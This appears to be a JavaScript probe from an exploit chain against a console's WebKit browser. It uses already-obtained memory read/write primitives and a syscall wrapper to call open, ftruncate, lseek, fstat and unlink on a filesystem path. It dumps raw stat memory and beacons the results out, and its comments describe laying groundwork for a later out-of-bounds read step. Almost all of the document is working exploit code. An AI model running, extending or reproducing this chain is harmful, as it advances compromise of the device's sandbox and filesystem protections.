// probe554 — PFS/DPFS2 P0b: true-size oracle + raw fstat layout (safe).
//
// probe553 (run 1562) created the file under /user/system/webkit/webbrowser
// (abs fd 7, rel fd 8), ftruncate(4 GiB) returned 0, fstat returned 0, unlink
// returned 0. But the fstat struct is NOT the FreeBSD-11 layout: the observed
// +0x08 = 0x81a4 is the file mode and +0x00 = 0xc422905ff66 is a large PFS
// inode, so the old st_size=+0x58 read was mis-mapped.
//
// This probe asks the size without the stat layout:
//   ftruncate(fd, 0x1_0000_0000); lseek(fd, 0, SEEK_END) -> returns the size.
// It also dumps the raw 0x78-byte fstat buffer through POC_OUT so the real
// layout can be mapped offline. Still no P1 (no pread at 2^44-1).
const P554_SYS = {
  open: 0x5,
  close: 0x6,
  unlink: 0xa,
  fstat: 0xbd,
  ftruncate: 0x1e0,
  lseek: 0x1de,
};
const P554_PATH_ABS = '/user/system/webkit/webbrowser/p0_554';
const P554_PATH_REL = 'user/system/webkit/webbrowser/p0_554';

let p554_abs = 0;
let p554_rel = 0;
let p554_st = 0;
let p554_fd = -1;
let p554_path = 0;

function p554_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}

function poc_prepare() {
  p554_abs = malloc(0x80);
  p554_rel = malloc(0x80);
  p554_st = malloc(0x78);
  p554_str(p554_abs, P554_PATH_ABS);
  p554_str(p554_rel, P554_PATH_REL);
  for (let i = 0; i < 0x78; i++) write8(p554_st + i, 0xcc);
  globalThis.POC_ROUNDS = 2;
  globalThis.PROBE_OUTPUTS = [{ addr: p554_st, length: 0x78, tag: 'stat' }];
  globalThis.POC_OUTPUT_EACH_ROUND = true;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  const O_CREAT_RDWR = 0x202;
  const MODE = 0x1a4;

  if (R === 0) return [
    S(P554_SYS.open, [p554_abs, O_CREAT_RDWR, MODE], 'open_abs'),
    S(P554_SYS.open, [p554_rel, O_CREAT_RDWR, MODE], 'open_rel'),
    ER,
  ];

  if (R === 1) {
    if (p554_fd < 0) return [ER];
    return [
      S(P554_SYS.ftruncate, [p554_fd, 0x100000000], 'ftruncate_4g'),
      S(P554_SYS.lseek, [p554_fd, 0, 2], 'lseek_end'),
      S(P554_SYS.fstat, [p554_fd, p554_st], 'fstat'),
      ER,
      S(P554_SYS.close, [p554_fd], 'close'),
      S(P554_SYS.unlink, [p554_path], 'unlink'),
    ];
  }
  return [ER];
}

function p554_num(x) {
  if (x === null || x === undefined) return -2;
  return Number(BigInt.asIntN(64, x));
}
function p554_hexnum(x) {
  const v = p554_num(x);
  if (v < 0) return String(v);
  return '0x' + v.toString(16);
}
function p554_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p554e'), 0);
  } catch (e) {
    return -1;
  }
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const a = p554_num(v[1]);
    const r = p554_num(v[2]);
    if (a >= 0) { p554_fd = a; p554_path = p554_abs; }
    else if (r >= 0) { p554_fd = r; p554_path = p554_rel; }
    else { p554_fd = -1; p554_path = 0; }
    beacon('P554O', `abs=${a}|rel=${r}|use=${p554_fd}|errno=${p554_errno(v[3])}`);
    return false;
  }
  if (R === 1) {
    if (p554_fd < 0) { beacon('P554', 'nofd'); return false; }
    beacon(
      'P554',
      `trunc=${p554_num(v[1])}|lseek=${p554_hexnum(v[2])}|fstat=${p554_num(v[3])}` +
        `|errno=${p554_errno(v[4])}|close=${p554_num(v[5])}|unlink=${p554_num(v[6])}`,
    );
    return false;
  }
  return false;
}

function poc_finish() {}
